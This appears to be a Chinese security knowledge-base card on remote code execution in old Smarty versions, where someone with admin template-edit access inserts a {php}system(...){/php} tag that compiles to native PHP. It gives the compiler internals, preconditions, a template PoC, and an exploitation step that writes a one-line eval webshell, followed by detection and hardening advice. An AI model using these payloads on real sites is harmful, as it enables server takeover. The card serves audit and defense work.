---
id: web-php-rce-smarty-php-tag-template-edit-rce
title: Smarty {php} 标签模板代码执行：后台模板编辑写入 {php}system(...){/php}，被 Smarty_Compiler 编译为原生 <?php ?> 在前台渲染执行
type: scenario
domain: web
path: web/php/rce
technique: smarty-php-tag-template-compile-rce
tags:
- php
- smarty
- template
- rce
- backend
- admin
- code-audit
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1176
  verified_at: '2026-12-13T17:38:05+08:00'
  notes: 已对照原文全文与40张截图核对：后台模板管理编辑index.html写入php标签system whoami后前台回显主机名、_compile_tag的case php把block3原样拼成PHP代码、block3调试值为换行system whoami换行、PHP_TAGS安全开关逻辑均一致；insert标签未进case insert且参数被字符串拼接、function.math.php的eval无调用点，已在正文按原文调试过程准确表述；未在本机复跑
url: /docs/web/php/rce/web-php-rce-smarty-php-tag-template-edit-rce/
draft: false
kb_aliases:
- Smarty {php} 标签
- _compile_tag case php
- $block[3] 代码注入
- smarty php tag RCE
- 后台模板编辑 getshell
- 模板编译代码执行
---

## 一句话结论

当后台模板编辑（或任意文件写）允许修改被 Smarty 渲染的模板文件时，在模板里加入 `{php}system('whoami');{/php}` 即可执行任意 PHP：`Smarty_Compiler::_compile_tag()` 的 `case 'php'` 会把标签体 `$block[3]` 原样拼成 `<?php ... ?>` 写进编译后的模板，前台渲染时由 PHP 直接执行，无需上传单独的 webshell 文件；若启用 `Smarty_Security` 且 `security_settings['PHP_TAGS']` 为 false，该标签会在编译期被拒绝。

## 原理

- **模板编译流程**：Smarty 渲染前把模板编译成 PHP 文件（默认 `templates_c` 缓存）。模板中的 `{php}...{/php}` 是内置 php 标签，`Smarty_Compiler::_compile_tag()` 用正则折叠块解析出 `$block` 数组——`$block[0]` 是完整标签文本、`$block[3]` 是标签体——在 `case 'php'` 分支中直接 `return '<?php ' . $block[3] . ' ?>';`，标签体因此成为编译模板里的原生 PHP 代码。
- **为什么可控即执行**：编译产物随后被 `include` 执行，不经过 `eval` 或内容过滤；模板文件内容完全由后台编辑器决定时，等价于往一个会被执行的 PHP 文件里写代码。原文 xdebug 调试确认 `$block[3]` 为 `\r\nsystem('whoami');\r\n`，保存后刷新首页即回显 `whoami` 结果（主机名用户）。
- **安全开关**：编译代码在 `case 'php'` 前检查 `if ($this->security && !$this->security_settings['PHP_TAGS']) { $this->_syntax_error('(secure mode) php tags not permitted'); return; }`。默认未启用 `Smarty_Security` 的老版本 Smarty 允许 `{php}`；启用安全策略并禁用 PHP_TAGS 后该标签失效。
- **为什么选 `{php}` 而不是其它标签**：原文还尝试了 `{insert}` 标签（`_compile_insert_tag` 生成 `smarty_core_run_insert_handler(...)` 调用）与 `plugins/function.math.php` 的 `eval($equation)`。`{insert}` 在模板里直接书写时未进入 `case 'insert'` 的预期分支；改用 `case 'php'` 调试时，参数被编译器当作字符串拼进 `smarty_core_run_insert_handler(array('args' => ...))` 文本、并未真正进入该函数执行。`function.math.php` 的 `eval` 在项目中找不到调用点。两条路径在原文环境中都未能触达可执行 sink，因此原文最终以 `{php}` 标签完成执行；`{php}` 是同一引擎里可直接落地的标签。
- **前提边界**：需要能修改一个会被渲染的模板文件并使其重新编译（模板编辑保存、任意文件写、模板缓存注入等）；如果目标启用了 Smarty 安全策略且 PHP_TAGS 关闭，则需换 Smarty SSTI/函数标签等其它路径。

## 触发条件

- 攻击者拥有后台模板编辑权限（或有任意文件写能落到模板目录/编译缓存目录）。
- 目标 Smarty 未启用 `Smarty_Security`，或安全策略允许 `PHP_TAGS`。
- 修改的模板会被前台请求渲染并触发重新编译（保存后 mtime 变化即可）。
- 模板目录与 `templates_c` 对 Web 进程可写。

## 利用步骤

1. 登录后台，进入模板管理，选择会被前台渲染的模板（如首页 `index.html`）进入编辑。
2. 在任意位置插入标签：`{php}system('whoami');{/php}`；需要回显时用 `phpinfo()`、`print_r(scandir('/'))` 等。
3. 保存模板，访问对应前台页面；模板重新编译并 include，命令/函数副作用出现。
4. 换成 `{php}file_put_contents('shell.php','<?php @eval($_POST[1]);?>');{/php}` 落独立 webshell，或直接写反弹 shell、内存马加载代码。
5. 若被安全策略拦截（报 `php tags not permitted`），改用 Smarty SSTI 的 `{function name=...}`/`{system(...)}` 等标签或其它模板写文件路径。

## PoC

模板内容（插入到任意被渲染的模板，如首页模板）：

```smarty
<body>
{php}
system('whoami');
{/php}
...
</body>
```

保存后访问首页，页面输出 Web 进程用户（原文回显 Windows 主机名与用户名），证明编译产物中的 PHP 已执行。说明：按原文与截图整理，未在本机复跑；原文环境为该 CMS 自带的老版本 Smarty。

## 变体与关联

- **同场景不同模板引擎**：OurPHPCMS 后台模板编辑写 `{system('whoami')}` 标签执行命令见 [[web-php-rce-ourphpcms-template-editor-system-tag]]；HkCms 用 `<?=` 短标签绕过语法黑名单见 [[web-php-rce-hkcms-template-edit-short-tag-recompile]]；易优CMS 后台模板追加 `<?=exec()?>` 见 [[web-php-rce-eyoucms-backend-template-php-exec-webshell]]。本卡机制是 Smarty 自带的 `{php}` 编译标签，不依赖向模板写 `<?php` 字面量。
- **同 CMS 其它入口**：lmxcms 模板编辑 `dir` 路径穿越任意文件写入见 [[web-php-rce-lmxcms-template-edit-dir-traversal-file-write]]；后台 SQL 写采集表字段后 eval 见 [[web-php-rce-lmxcms-sqlset-collect-array-eval]]。
- **Smarty 安全策略与绕过**：`Smarty_Security` 的 `php_tags`/`PHP_TAGS` 是 `{php}` 的开关；若被禁用，可参考 Smarty disableSecurity / function 标签注入路径 [[web-generic-ssti-smarty-disable-security-template-object-function-tag-rce]] 与 Smarty 直接 RCE 绕过卡 [[web-generic-ssti-smarty-direct-rce-v4-v5-bypass]]。
- **边界**：未启用安全策略只是默认配置，不保证所有版本都支持 `{php}`（Smarty 3 起该标签默认行为随版本/配置变化，需按目标验证）；模板不可写或编译缓存不可写时该路径不成立。

## 检测与防御

- 模板层：启用 `Smarty_Security` 并关闭 php 标签（`PHP_TAGS`/`php_tags = false`），在编译期拒绝 `{php}`；对模板编辑内容做白名单，不允许出现 `{php`、`<?php`、`<?=` 等可执行语法。
- 权限层：后台模板管理仅限超级管理员并留审计；模板目录与编译缓存目录对 Web 进程只给必要写权限，禁止通过任意文件写落模板。
- 检测：审计模板文件与 `templates_c` 编译缓存的变更，监控新增 `{php}`/短标签内容、模板保存请求后的前台异常命令执行；RASP 监控模板编译产物中出现用户可控 PHP 语句。
- 加固：及时升级 Smarty 并按官方建议启用安全策略；生产环境关闭在线模板编辑，模板发布走代码仓库与发布流程。
